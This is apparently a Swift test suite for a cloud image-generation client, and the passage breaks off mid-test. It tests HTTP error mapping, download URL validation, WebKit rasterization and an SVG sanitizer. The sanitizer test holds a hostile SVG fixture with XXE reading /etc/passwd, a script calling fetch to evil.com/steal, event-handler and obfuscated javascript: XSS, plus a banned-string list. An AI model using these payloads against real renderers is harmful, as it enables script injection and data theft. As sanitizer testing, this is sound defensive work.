import CoreGraphics
import Foundation
import ImageIO
import Testing
#if canImport(WebKit)
import WebKit
#endif
@testable import ZDRProtocol
import ZDRCrypto

// MARK: - Isolated URLProtocol Stub for ZDR Cloud Image API Tests

private final class CloudImageMockRegistry: @unchecked Sendable {
    typealias Handler = @Sendable (URLRequest) throws -> (HTTPURLResponse, Data)

    private let lock = NSLock()
    private var handlers: [String: Handler] = [:]

    func register(host: String, handler: @escaping Handler) {
        lock.withLock {
            handlers[host] = handler
        }
    }

    func unregister(host: String) {
        _ = lock.withLock {
            handlers.removeValue(forKey: host)
        }
    }

    func handler(for host: String) -> Handler? {
        lock.withLock {
            handlers[host]
        }
    }
}

private final class CloudImageMockURLProtocol: URLProtocol, @unchecked Sendable {
    private static let registry = CloudImageMockRegistry()

    static func register(host: String, handler: @escaping CloudImageMockRegistry.Handler) {
        registry.register(host: host, handler: handler)
    }

    static func unregister(host: String) {
        registry.unregister(host: host)
    }

    override class func canInit(with request: URLRequest) -> Bool {
        guard let host = request.url?.host else { return false }
        return registry.handler(for: host) != nil
    }

    override class func canonicalRequest(for request: URLRequest) -> URLRequest {
        request
    }

    override func startLoading() {
        guard let host = request.url?.host,
              let handler = Self.registry.handler(for: host) else {
            client?.urlProtocol(self, didFailWithError: URLError(.cannotFindHost))
            return
        }
        do {
            let (response, data) = try handler(request)
            client?.urlProtocol(self, didReceive: response, cacheStoragePolicy: .notAllowed)
            if !data.isEmpty {
                client?.urlProtocol(self, didLoad: data)
            }
            client?.urlProtocolDidFinishLoading(self)
        } catch {
            client?.urlProtocol(self, didFailWithError: error)
        }
    }

    override func stopLoading() {}
}

private final class CapturedRequestsBox: @unchecked Sendable {
    private let lock = NSLock()
    private var paths: [String] = []
    private var bodies: [Data] = []
    private var authHeaders: [String?] = []

    func record(_ request: URLRequest) {
        let body = Self.readBody(from: request)
        lock.withLock {
            paths.append(request.url?.path ?? "")
            if let body {
                bodies.append(body)
            }
            authHeaders.append(request.value(forHTTPHeaderField: "Authorization"))
        }
    }

    var recordedPaths: [String] {
        lock.withLock { paths }
    }

    var recordedBodies: [Data] {
        lock.withLock { bodies }
    }

    var recordedAuthHeaders: [String?] {
        lock.withLock { authHeaders }
    }

    private static func readBody(from request: URLRequest) -> Data? {
        if let body = request.httpBody { return body }
        guard let stream = request.httpBodyStream else { return nil }
        stream.open()
        defer { stream.close() }
        var data = Data()
        var buffer = [UInt8](repeating: 0, count: 4096)
        while stream.hasBytesAvailable {
            let count = stream.read(&buffer, maxLength: buffer.count)
            if count > 0 {
                data.append(buffer, count: count)
            } else {
                break
            }
        }
        return data
    }
}

@Suite("ZDR.sh Cloud Image API, SVG Sanitizer & Offline WebKit Rasterizer")
struct ZDRCloudImageAPITests {
    private func makeTransport(
        host: String,
        apiKey: String? = "zdr_test_image_key_0123456789abcdef",
        allowLoopback: Bool = false,
        handler: @escaping CloudImageMockRegistry.Handler
    ) throws -> ZDRCloudTransport {
        CloudImageMockURLProtocol.register(host: host, handler: handler)
        let session = ZDRURLSessionFactory.makeEphemeralTLS13Session(
            protocolClasses: [CloudImageMockURLProtocol.self]
        )
        let origin = URL(string: "https://\(host)")!
        return try ZDRCloudTransport(
            appOrigin: origin,
            apiOrigin: origin,
            apiKey: apiKey,
            session: session,
            allowLoopbackForTesting: allowLoopback
        )
    }

    // MARK: - 1. ZdrModelInfo / ZDRCloudModel output_modalities

    @Test("ZdrModelInfo decodes output_modalities and exposes supportsImageOutput cleanly")
    func modelInfoOutputModalitiesDecoding() async throws {
        // Explicit image modality
        let imageModelJSON = """
        {
            "id": "zdr-image-1",
            "display_name": "ZDR Image 1",
            "series_color_hex": "#a855f7",
            "context_window": 4096,
            "max_output_tokens": 1024,
            "input_eur_per_1m": 0.1,
            "output_eur_per_1m": 0.4,
            "route_description": "Zero-retention image model",
            "output_modalities": ["IMAGE"]
        }
        """
        let imageModel: ZDRCloudModel = try JSONDecoder().decode(ZDRCloudModel.self, from: Data(imageModelJSON.utf8))
        #expect(imageModel.outputModalities == ["IMAGE"])
        #expect(imageModel.supportsImageOutput == true)

        // Default fallback when output_modalities is absent
        let legacyModelJSON = """
        {
            "id": "deepseek-v4.1-flash",
            "display_name": "DeepSeek V4.1 Flash",
            "series_color_hex": "#a855f7",
            "context_window": 1048576,
            "max_output_tokens": 393216,
            "input_eur_per_1m": 0.18,
            "output_eur_per_1m": 0.52,
            "route_description": "Fast everyday model"
        }
        """
        let legacyModel = try JSONDecoder().decode(ZdrModelInfo.self, from: Data(legacyModelJSON.utf8))
        #expect(legacyModel.outputModalities == ["text"])
        #expect(legacyModel.supportsImageOutput == false)

        // Live fetchModels() parses output_modalities from GET /v1/models
        let host = "zdr-models-img-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: host) }
        let transport = try makeTransport(host: host) { req in
            let body = """
            {
                "data": [
                    { "id": "deepseek-v4.1-flash", "output_modalities": ["text"] },
                    { "id": "zdr-flux-1", "name": "ZDR Flux", "output_modalities": ["image"] },
                    { "id": "text-embedding-3", "output_modalities": ["embedding"] }
                ]
            }
            """
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: ["Content-Type": "application/json"]
            )!
            return (resp, Data(body.utf8))
        }

        let fetched = try await transport.fetchModels()
        #expect(fetched.count == 2)
        let chatModel = try #require(fetched.first(where: { $0.id == "deepseek-v4.1-flash" }))
        #expect(chatModel.supportsImageOutput == false)
        let imgModel = try #require(fetched.first(where: { $0.id == "zdr-flux-1" }))
        #expect(imgModel.supportsImageOutput == true)
        #expect(imgModel.outputModalities == ["image"])
    }

    // MARK: - 2. Path 1: Native POST /v1/images/generations

    @Test("Path 1 decodes b64_json and strictly HTTPS URL responses while verifying ZDR headers and size limits")
    func path1NativeImageGenerationSuccessAndSecurity() async throws {
        let samplePNG = ZDRCloudImageGenerator.makeSampleArchitecturalLandscapePNG(size: 128)
        let host = "zdr-img-p1-\(UUID().uuidString.lowercased()).test"
        let cdnHost = "cdn-img-p1-\(UUID().uuidString.lowercased()).test"
        defer {
            CloudImageMockURLProtocol.unregister(host: host)
            CloudImageMockURLProtocol.unregister(host: cdnHost)
        }

        // 1. b64_json response with X-Token-Retention: zdr
        let capture = CapturedRequestsBox()
        let transport = try makeTransport(host: host) { req in
            capture.record(req)
            let b64 = samplePNG.base64EncodedString()
            let json = "{\"data\":[{\"b64_json\":\"\(b64)\"}]}"
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: [
                    "Content-Type": "application/json",
                    "X-Token-Retention": "zdr"
                ]
            )!
            return (resp, Data(json.utf8))
        }

        let b64Bytes = try await transport.generateCloudImage(
            prompt: "Minimalist glass studio at dusk",
            style: .illustration,
            modelID: "zdr-flux-1"
        )
        #expect(b64Bytes == samplePNG)
        #expect(capture.recordedPaths == ["/v1/images/generations"])
        let rawBody = try #require(capture.recordedBodies.first)
        let parsedBody = try #require(try JSONSerialization.jsonObject(with: rawBody) as? [String: Any])
        #expect(parsedBody["model"] as? String == "zdr-flux-1")
        #expect(parsedBody["n"] as? Int == 1)
        #expect(parsedBody["size"] as? String == "1024x1024")
        #expect(parsedBody["response_format"] as? String == "b64_json")

        // 2. HTTPS URL response downloads bytes without leaking Bearer key
        let cdnCapture = CapturedRequestsBox()
        CloudImageMockURLProtocol.register(host: cdnHost) { req in
            cdnCapture.record(req)
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: [
                    "Content-Type": "image/png",
                    "Content-Length": "\(samplePNG.count)"
                ]
            )!
            return (resp, samplePNG)
        }
        let hostURL = "zdr-img-url-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: hostURL) }
        let transportURL = try makeTransport(host: hostURL) { req in
            let json = "{\"data\":[{\"url\":\"https://\(cdnHost)/render.png\"}]}"
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: [
                    "Content-Type": "application/json",
                    "X-Token-Retention": "zero"
                ]
            )!
            return (resp, Data(json.utf8))
        }
        let downloaded = try await transportURL.generateCloudImage(
            prompt: "Pine courtyard",
            style: .sketch,
            modelID: nil
        )
        #expect(downloaded == samplePNG)
        #expect(cdnCapture.recordedAuthHeaders == [nil])

        // 3. Rejects cleartext HTTP download URL and userinfo URLs
        #expect(throws: ZDRTransportError.insecureTransportBlocked) {
            try ZDRCloudTransport.validateImageDownloadURL(URL(string: "http://example.com/img.png")!)
        }
        #expect(throws: ZDRTransportError.insecureTransportBlocked) {
            try ZDRCloudTransport.validateImageDownloadURL(URL(string: "https://user:pass@example.com/img.png")!)
        }
        #expect(throws: ZDRTransportError.insecureTransportBlocked) {
            try ZDRCloudTransport.validateImageDownloadURL(URL(string: "/relative/img.png")!)
        }
        try ZDRCloudTransport.validateImageDownloadURL(
            URL(string: "http://127.0.0.1:8080/img.png")!,
            allowLoopback: true
        )

        // 4. Rejects oversized URL download (> 16 MiB) via Content-Length
        let oversizedCDN = "cdn-oversized-\(UUID().uuidString.lowercased()).test"
        let hostOversized = "zdr-oversized-\(UUID().uuidString.lowercased()).test"
        defer {
            CloudImageMockURLProtocol.unregister(host: oversizedCDN)
            CloudImageMockURLProtocol.unregister(host: hostOversized)
        }
        CloudImageMockURLProtocol.register(host: oversizedCDN) { req in
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: [
                    "Content-Type": "image/png",
                    "Content-Length": "\(ZDRCloudTransport.maxCloudImageDownloadBytes + 1024)"
                ]
            )!
            return (resp, Data([0x89, 0x50, 0x4E, 0x47]))
        }
        let transportOversized = try makeTransport(host: hostOversized) { req in
            let json = "{\"data\":[{\"url\":\"https://\(oversizedCDN)/huge.png\"}]}"
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: ["Content-Type": "application/json", "X-Token-Retention": "zdr"]
            )!
            return (resp, Data(json.utf8))
        }
        do {
            _ = try await transportOversized.generateCloudImage(prompt: "Huge", style: .animation, modelID: "m")
            Issue.record("Expected frameTooLarge")
        } catch let err as ZDRTransportError {
            #expect(err == .frameTooLarge)
        }

        // 5. Rejects empty URL download body, HTTP 500 on image CDN, network error, and URLError.cancelled
        let emptyCDN = "cdn-empty-\(UUID().uuidString.lowercased()).test"
        let hostEmpty = "zdr-empty-\(UUID().uuidString.lowercased()).test"
        defer {
            CloudImageMockURLProtocol.unregister(host: emptyCDN)
            CloudImageMockURLProtocol.unregister(host: hostEmpty)
        }
        CloudImageMockURLProtocol.register(host: emptyCDN) { req in
            switch req.url?.path {
            case "/fail.png":
                let resp = HTTPURLResponse(url: req.url!, statusCode: 500, httpVersion: "HTTP/1.1", headerFields: nil)!
                return (resp, Data())
            case "/neterr.png":
                throw URLError(.notConnectedToInternet)
            case "/cancel.png":
                throw URLError(.cancelled)
            default:
                let resp = HTTPURLResponse(url: req.url!, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: nil)!
                return (resp, Data())
            }
        }
        let cdnPathsBox = CapturedRequestsBox()
        let transportEmpty = try makeTransport(host: hostEmpty) { req in
            cdnPathsBox.record(req)
            let path: String
            switch cdnPathsBox.recordedPaths.count {
            case 1: path = "/empty.png"
            case 2: path = "/fail.png"
            case 3: path = "/neterr.png"
            default: path = "/cancel.png"
            }
            let json = "{\"data\":[{\"url\":\"https://\(emptyCDN)\(path)\"}]}"
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: ["X-Token-Retention": "zdr"]
            )!
            return (resp, Data(json.utf8))
        }
        do {
            _ = try await transportEmpty.generateCloudImage(prompt: "Empty", style: .illustration, modelID: "m")
            Issue.record("Expected creationFailed")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .creationFailed)
        }
        do {
            _ = try await transportEmpty.generateCloudImage(prompt: "CDN 500", style: .illustration, modelID: "m")
            Issue.record("Expected serverError(500)")
        } catch let err as ZDRTransportError {
            #expect(err == .serverError(statusCode: 500))
        }
        do {
            _ = try await transportEmpty.generateCloudImage(prompt: "CDN neterr", style: .illustration, modelID: "m")
            Issue.record("Expected networkFailure")
        } catch let err as ZDRTransportError {
            if case .networkFailure = err {} else { Issue.record("Expected networkFailure, got \(err)") }
        }
        do {
            _ = try await transportEmpty.generateCloudImage(prompt: "CDN cancel", style: .illustration, modelID: "m")
            Issue.record("Expected CancellationError")
        } catch is CancellationError {
            // Expected
        }

        // 6. Request cancellation maps URLError.cancelled cleanly to CancellationError
        let hostCancel = "zdr-cancel-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: hostCancel) }
        let transportCancel = try makeTransport(host: hostCancel) { _ in
            throw URLError(.cancelled)
        }
        do {
            _ = try await transportCancel.generateCloudImage(prompt: "Cancel me", style: .sketch, modelID: "m")
            Issue.record("Expected CancellationError")
        } catch is CancellationError {
            // Expected
        }
    }

    @Test("Path 1 maps HTTP 401/402/404/429/503/500, missing/non-ZDR retention headers, and invalid payloads")
    func path1StatusAndRetentionErrorMapping() async throws {
        // Unauthenticated transport throws .unauthorized; empty prompt throws .emptyPrompt
        let noKeyHost = "zdr-nokey-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: noKeyHost) }
        let noKeyTransport = try makeTransport(host: noKeyHost, apiKey: nil) { req in
            (HTTPURLResponse(url: req.url!, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: nil)!, Data())
        }
        do {
            _ = try await noKeyTransport.generateCloudImage(prompt: "Bridge", style: .illustration, modelID: nil)
            Issue.record("Expected unauthorized")
        } catch let err as ZDRTransportError {
            #expect(err == .unauthorized)
        }

        let cases: [(Int, [String: String], ZDRTransportError)] = [
            (401, [:], .unauthorized),
            (402, [:], .insufficientBalance),
            (404, [:], .imageEndpointUnserved),
            (429, ["Retry-After": "9"], .rateLimited(retryAfterSeconds: 9)),
            (503, [:], .zdrRouteUnavailable),
            (500, [:], .serverError(statusCode: 500))
        ]

        for (status, headers, expected) in cases {
            let host = "zdr-err-\(status)-\(UUID().uuidString.lowercased()).test"
            defer { CloudImageMockURLProtocol.unregister(host: host) }
            let transport = try makeTransport(host: host) { req in
                let resp = HTTPURLResponse(url: req.url!, statusCode: status, httpVersion: "HTTP/1.1", headerFields: headers)!
                return (resp, Data("{\"error\":\"test\"}".utf8))
            }
            do {
                _ = try await transport.generateCloudImage(prompt: "Lantern", style: .animation, modelID: "img-m")
                Issue.record("Expected \(expected) for HTTP \(status)")
            } catch let err as ZDRTransportError {
                #expect(err == expected)
            }
        }

        // Fail closed when X-Token-Retention is missing or "standard"
        for headerVal in [nil as String?, "standard"] {
            let host = "zdr-ret-\(UUID().uuidString.lowercased()).test"
            defer { CloudImageMockURLProtocol.unregister(host: host) }
            let transport = try makeTransport(host: host) { req in
                var fields: [String: String] = ["Content-Type": "application/json"]
                if let headerVal { fields["X-Token-Retention"] = headerVal }
                let resp = HTTPURLResponse(url: req.url!, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: fields)!
                return (resp, Data("{\"data\":[{\"b64_json\":\"iVBORw0KGgo=\"}]}".utf8))
            }
            do {
                _ = try await transport.generateCloudImage(prompt: "Lantern", style: .sketch, modelID: "img-m")
                Issue.record("Expected zdrRetentionUnverified")
            } catch let err as ZDRTransportError {
                #expect(err == .zdrRetentionUnverified)
            }
        }

        // Empty prompt, bad JSON, invalid base64, empty item
        let hostPayloads = "zdr-badpayload-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: hostPayloads) }
        let box = CapturedRequestsBox()
        let transportPayloads = try makeTransport(host: hostPayloads) { req in
            box.record(req)
            let idx = box.recordedPaths.count
            let body: String
            switch idx {
            case 1: body = "{\"data\":[]}"
            case 2: body = "{\"data\":[{\"b64_json\":\"!!!not-base64!!!\"}]}"
            default: body = "{\"data\":[{}]}"
            }
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: ["X-Token-Retention": "zdr"]
            )!
            return (resp, Data(body.utf8))
        }

        do {
            _ = try await transportPayloads.generateCloudImage(prompt: "   ", style: .illustration, modelID: nil)
            Issue.record("Expected emptyPrompt")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .emptyPrompt)
        }
        do {
            _ = try await transportPayloads.generateCloudImage(prompt: "One", style: .illustration, modelID: nil)
            Issue.record("Expected creationFailed for empty data array")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .creationFailed)
        }
        do {
            _ = try await transportPayloads.generateCloudImage(prompt: "Two", style: .illustration, modelID: nil)
            Issue.record("Expected encodingFailed for invalid base64")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .encodingFailed)
        }
        do {
            _ = try await transportPayloads.generateCloudImage(prompt: "Three", style: .illustration, modelID: nil)
            Issue.record("Expected creationFailed for empty entry")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .creationFailed)
        }
    }

    // MARK: - 3. ZDRSVGSanitizer Security & Extraction Tests

    @Test("ZDRSVGSanitizer extracts SVG, enforces 512 KiB limit, and strips every XSS/SSRF vector while preserving safe defs")
    func svgSanitizerSecuritySuite() throws {
        let hostile = """
        Here is your artwork:
        ```svg
        <?xml version="1.0"?>
        <?xml-stylesheet type="text/xsl" href="https://evil.com/x.xsl"?>
        <!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
        <!-- stealth comment -->
        <svg viewBox="0 0 1024 1024" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" onload="alert(1)">
          <defs>
            <linearGradient id="skyGrad" x1="0" y1="0" x2="0" y2="1">
              <stop offset="0%" stop-color="#1b2234"/>
              <stop offset="100%" stop-color="#e39d6b"/>
            </linearGradient>
            <style>
              @import url("https://evil.com/track.css");
              .bg { fill: url(#skyGrad); background: url(http://evil.com/leak.png); }
            </style>
          </defs>
          <script>fetch('https://evil.com/steal')</script>
          <scr<script></script>ipt>alert(2)</script>
          <svg:script>alert(3)</svg:script>
          <foreignObject width="200" height="200"><body xmlns="http://www.w3.org/1999/xhtml"><p>Bad</p></body></foreignObject>
          <iframe src="https://evil.com/frame"></iframe>
          <object data="https://evil.com/obj"></object>
          <embed src="https://evil.com/embed"/>
          <applet code="Evil.class"></applet>
          <image href="https://evil.com/pixel.png" width="10" height="10"/>
          <image xlink:href="file:///etc/hosts" width="10" height="10"/>
          <image href="data:text/html,<script>alert(4)</script>" width="10" height="10"/>
          <image href="relative-external.png" width="10" height="10"/>
          <image href="data:image/png;base64,iVBORw0KGgo=" width="8" height="8"/>
          <image href="data:image/jpeg;base64,/9j/4AAQ" width="8" height="8"/>
          <image href="data:image/webp;base64,UklGRg==" width="8" height="8"/>
          <a href="javascript:alert(5)" xlink:href="java&#x09;script:alert(6)">
            <rect class="bg" width="1024" height="1024" fill="url(#skyGrad)" onclick="steal()" onmouseover='bad()' onerror=boom/>
          </a>
          <a href="&#106;avascript:alert(7)" xlink:href="   ">
            <circle cx="512" cy="512" r="180" fill="#f7c873"/>
          </a>
          <use href="#skyGrad"/>
        </svg>
        ```
        """

        let cleaned = try #require(ZDRSVGSanitizer.sanitize(hostile))
        let lower = cleaned.lowercased()

        // Preserves valid vector structure & canonical namespaces & local #grad references
        #expect(lower.hasPrefix("<svg"))
        #expect(lower.hasSuffix("</svg>"))
        #expect(cleaned.contains(#"xmlns="http://www.w3.org/2000/svg""#))
        #expect(cleaned.contains(##"fill="url(#skyGrad)""##))
        #expect(cleaned.contains(##"<circle cx="512" cy="512" r="180" fill="#f7c873"/>"##))
        #expect(cleaned.contains(##"href="#skyGrad""##))
        #expect(cleaned.contains("data:image/png;base64,iVBORw0KGgo="))

        // Strips EVERY forbidden tag, event handler, directive, and external URL
        for banned in [
            "<script", "</script", "foreignobject", "<iframe", "<object", "<embed", "<applet",
            "onload=", "onclick=", "onmouseover=", "onerror=",
            "javascript:", "@import", "evil.com", "file://", "data:text/html",
            "<!doctype", "<!entity", "xml-stylesheet", "stealth comment", "relative-external.png"
        ] {
            #expect(!lower.contains(banned), "Sanitized SVG still contained '\(banned)': \(cleaned)")
        }

        // Injects xmlns when missing on minimal SVG
        let minimal = try #require(ZDRSVGSanitizer.sanitize("<svg viewBox=\"0 0 100 100\"><rect width=\"100\" height=\"100\"/></svg>"))
        #expect(minimal.contains(#"xmlns="http://www.w3.org/2000/svg""#))

        // Rejects non-SVG text and oversized (> 512 KiB) SVGs
        #expect(ZDRSVGSanitizer.sanitize("No vector artwork here") == nil)
        #expect(ZDRSVGSanitizer.sanitize("<svg viewBox=\"0 0 10 10\">unclosed") == nil)
        let oversizedPayload = "<svg viewBox=\"0 0 1024 1024\">"
            + String(repeating: "<rect width=\"1\" height=\"1\"/>", count: 22_000)
            + "</svg>"
        #expect(oversizedPayload.utf8.count > ZDRSVGSanitizer.maxSVGBytes)
        #expect(ZDRSVGSanitizer.sanitize(oversizedPayload) == nil)
    }

    // MARK: - 4. ZDRSVGRasterizer (Policy + Live WKWebView)

    @Test("ZDRSVGRasterizer strictly blocks non-about:blank navigations and rasterizes crisp PNGs via offline WKWebView")
    @MainActor
    func svgRasterizerPolicyAndLiveWebKitRender() async throws {
        // Navigation policy tests
        #expect(ZDRSVGRasterizer.shouldAllowNavigation(url: URL(string: "about:blank")) == true)
        #expect(ZDRSVGRasterizer.shouldAllowNavigation(url: nil) == false)
        #expect(ZDRSVGRasterizer.shouldAllowNavigation(url: URL(string: "https://api.zdr.sh")) == false)
        #expect(ZDRSVGRasterizer.shouldAllowNavigation(url: URL(string: "http://127.0.0.1:8080")) == false)
        #expect(ZDRSVGRasterizer.shouldAllowNavigation(url: URL(string: "file:///etc/passwd")) == false)
        #expect(ZDRSVGRasterizer.shouldAllowNavigation(url: URL(string: "javascript:alert(1)")) == false)

        // CSP HTML wrapper check
        let html = ZDRSVGRasterizer.buildHTMLDocument(for: "<svg></svg>")
        #expect(html.contains("default-src 'none'"))
        #expect(html.contains("script-src 'none'"))
        #expect(html.contains("connect-src 'none'"))

        // Invalid SVG throws .creationFailed
        do {
            _ = try await ZDRSVGRasterizer.rasterize(svg: "plain text without svg", size: 256)
            Issue.record("Expected creationFailed")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .creationFailed)
        }

        // Live WKWebView offline rasterization produces exact PNG dimensions
        let artworkSVG = """
        <svg viewBox="0 0 1024 1024" xmlns="http://www.w3.org/2000/svg">
          <defs>
            <linearGradient id="g" x1="0" y1="0" x2="0" y2="1">
              <stop offset="0%" stop-color="#141824"/>
              <stop offset="100%" stop-color="#d88c5a"/>
            </linearGradient>
          </defs>
          <rect width="1024" height="1024" fill="url(#g)"/>
          <circle cx="512" cy="420" r="160" fill="#f9e2ba"/>
          <polygon points="0,720 340,480 680,680 1024,520 1024,1024 0,1024" fill="#1e2433"/>
        </svg>
        """
        let png256 = try await ZDRSVGRasterizer.rasterize(svg: artworkSVG, size: 256)
        #expect(png256.starts(with: Data([0x89, 0x50, 0x4E, 0x47])))
        let source = try #require(CGImageSourceCreateWithData(png256 as CFData, nil))
        let cg = try #require(CGImageSourceCreateImageAtIndex(source, 0, nil))
        #expect(cg.width == 256)
        #expect(cg.height == 256)

        // Same-size normalization fast path returns directly
        let same = ZDRSVGRasterizer.normalizeCGImage(cg, targetSize: 256)
        #expect(same.width == 256 && same.height == 256)
        let resized = ZDRSVGRasterizer.normalizeCGImage(cg, targetSize: 128)
        #expect(resized.width == 128 && resized.height == 128)

        // NavigationBridge error & cancellation callbacks resume cleanly without leaking
        #if canImport(WebKit) && canImport(UIKit)
        let webView = WKWebView(frame: CGRect(x: 0, y: 0, width: 64, height: 64))
        let cancelBridge = ZDRSVGRasterizer.NavigationBridge()
        let cancelTask = Task { @MainActor in
            try await cancelBridge.load(html: "<html></html>", in: webView)
        }
        try await Task.sleep(nanoseconds: 10_000_000)
        cancelBridge.cancel()
        do {
            try await cancelTask.value
            Issue.record("Expected CancellationError")
        } catch is CancellationError {}

        let failBridge = ZDRSVGRasterizer.NavigationBridge()
        let failTask = Task { @MainActor in
            try await failBridge.load(html: "<html></html>", in: webView)
        }
        try await Task.sleep(nanoseconds: 10_000_000)
        failBridge.webView(webView, didFail: nil, withError: URLError(.badURL))
        do {
            try await failTask.value
            Issue.record("Expected encodingFailed")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .encodingFailed)
        }

        let provBridge = ZDRSVGRasterizer.NavigationBridge()
        let provTask = Task { @MainActor in
            try await provBridge.load(html: "<html></html>", in: webView)
        }
        try await Task.sleep(nanoseconds: 10_000_000)
        provBridge.webView(webView, didFailProvisionalNavigation: nil, withError: URLError(.badURL))
        do {
            try await provTask.value
            Issue.record("Expected encodingFailed")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .encodingFailed)
        }

        let termBridge = ZDRSVGRasterizer.NavigationBridge()
        let termTask = Task { @MainActor in
            try await termBridge.load(html: "<html></html>", in: webView)
        }
        try await Task.sleep(nanoseconds: 10_000_000)
        termBridge.webViewWebContentProcessDidTerminate(webView)
        do {
            try await termTask.value
            Issue.record("Expected encodingFailed")
        } catch let err as ZDRImageGenerationError {
            #expect(err == .encodingFailed)
        }
        #endif

        // Default ZDRCloudImageGenerator(transport:) exercises default modelSelectionProvider + live WKWebView rasterizer E2E
        let e2eHost = "zdr-e2e-wk-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: e2eHost) }
        let e2eTransport = try makeTransport(host: e2eHost) { req in
            let payload: [String: Any] = ["choices": [["message": ["content": artworkSVG]]]]
            let data = try JSONSerialization.data(withJSONObject: payload)
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: ["X-Token-Retention": "zdr"]
            )!
            return (resp, data)
        }
        let defaultCloudGen = ZDRCloudImageGenerator(transport: e2eTransport, imageSize: 128)
        let e2ePNG = try await defaultCloudGen.generatePNG(prompt: "Twilight horizon", style: .illustration)
        #expect(e2ePNG.starts(with: Data([0x89, 0x50, 0x4E, 0x47])))
    }

    // MARK: - 5. Path 2 & Dual-Path Seamless Fallback

    @Test("ZDRCloudImageGenerator routes Path 1 -> 404 seamless Path 2 fallback, direct Path 2, and strict error propagation")
    func dualPathRoutingAndFallback() async throws {
        let samplePNG = ZDRCloudImageGenerator.makeSampleArchitecturalLandscapePNG(size: 64)
        let validSVG = """
        <svg viewBox="0 0 1024 1024" xmlns="http://www.w3.org/2000/svg">
          <rect width="1024" height="1024" fill="#12161f"/>
          <circle cx="512" cy="512" r="240" fill="#a855f7"/>
        </svg>
        """

        // 1. Path 1 returns 404 -> seamlessly falls back to Path 2 (/v1/chat/completions)
        let hostFallback = "zdr-dual-fb-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: hostFallback) }
        let capture = CapturedRequestsBox()
        let transportFallback = try makeTransport(host: hostFallback) { req in
            capture.record(req)
            if req.url?.path == "/v1/images/generations" {
                let resp = HTTPURLResponse(url: req.url!, statusCode: 404, httpVersion: "HTTP/1.1", headerFields: nil)!
                return (resp, Data("{\"error\":\"unserved\"}".utf8))
            }
            let payload: [String: Any] = [
                "choices": [
                    [
                        "message": [
                            "content": [
                                ["type": "text", "text": validSVG]
                            ]
                        ]
                    ]
                ]
            ]
            let data = try JSONSerialization.data(withJSONObject: payload)
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: ["Content-Type": "application/json", "X-Token-Retention": "zdr"]
            )!
            return (resp, data)
        }

        let generator = ZDRCloudImageGenerator(
            transport: transportFallback,
            modelSelectionProvider: { ("deepseek-v4.1-flash", "zdr-flux-1") },
            svgRasterizer: { svg, size in
                #expect(svg.contains("<circle"))
                #expect(size == 1024)
                return samplePNG
            }
        )
        let rendered = try await generator.generatePNG(prompt: "Moonlit lantern", style: .sketch)
        #expect(rendered == samplePNG)
        #expect(capture.recordedPaths == ["/v1/images/generations", "/v1/chat/completions"])

        // Inspect Path 2 request JSON: stream == false, max_tokens == 4096
        let chatBody = try #require(capture.recordedBodies.last)
        let chatObj = try #require(try JSONSerialization.jsonObject(with: chatBody) as? [String: Any])
        #expect(chatObj["stream"] as? Bool == false)
        #expect(chatObj["max_tokens"] as? Int == 4096)
        #expect(chatObj["model"] as? String == "deepseek-v4.1-flash")

        // 2. When no image model is mounted, goes straight to Path 2 without hitting /v1/images/generations
        let captureDirect = CapturedRequestsBox()
        let hostDirect = "zdr-dual-p2-\(UUID().uuidString.lowercased()).test"
        defer { CloudImageMockURLProtocol.unregister(host: hostDirect) }
        let transportDirect = try makeTransport(host: hostDirect) { req in
            captureDirect.record(req)
            let payload: [String: Any] = [
                "choices": [["message": ["content": validSVG]]]
            ]
            let data = try JSONSerialization.data(withJSONObject: payload)
            let resp = HTTPURLResponse(
                url: req.url!,
                statusCode: 200,
                httpVersion: "HTTP/1.1",
                headerFields: ["X-Token-Retention": "zero"]
            )!
            return (resp, data)
        }
        let directGen = ZDRCloudImageGenerator(
            transport: transportDirect,
            modelSelectionProvider: { ("glm-5.3", nil) },
            svgRasterizer: { _, _ in samplePNG }
        )
        let renderedDirect = try await directGen.generatePNG(prompt: "Quiet cedar pavilion", style: .animation)
        #expect(renderedDirect == samplePNG)
        #expect(captureDirect.recordedPaths == ["/v1/chat/completions"])

        // 3. Empty rasterizer output throws .encodingFailed
        let emptyRasterGen = ZDRCloudImageGenerator(
            transport: transportDirect,
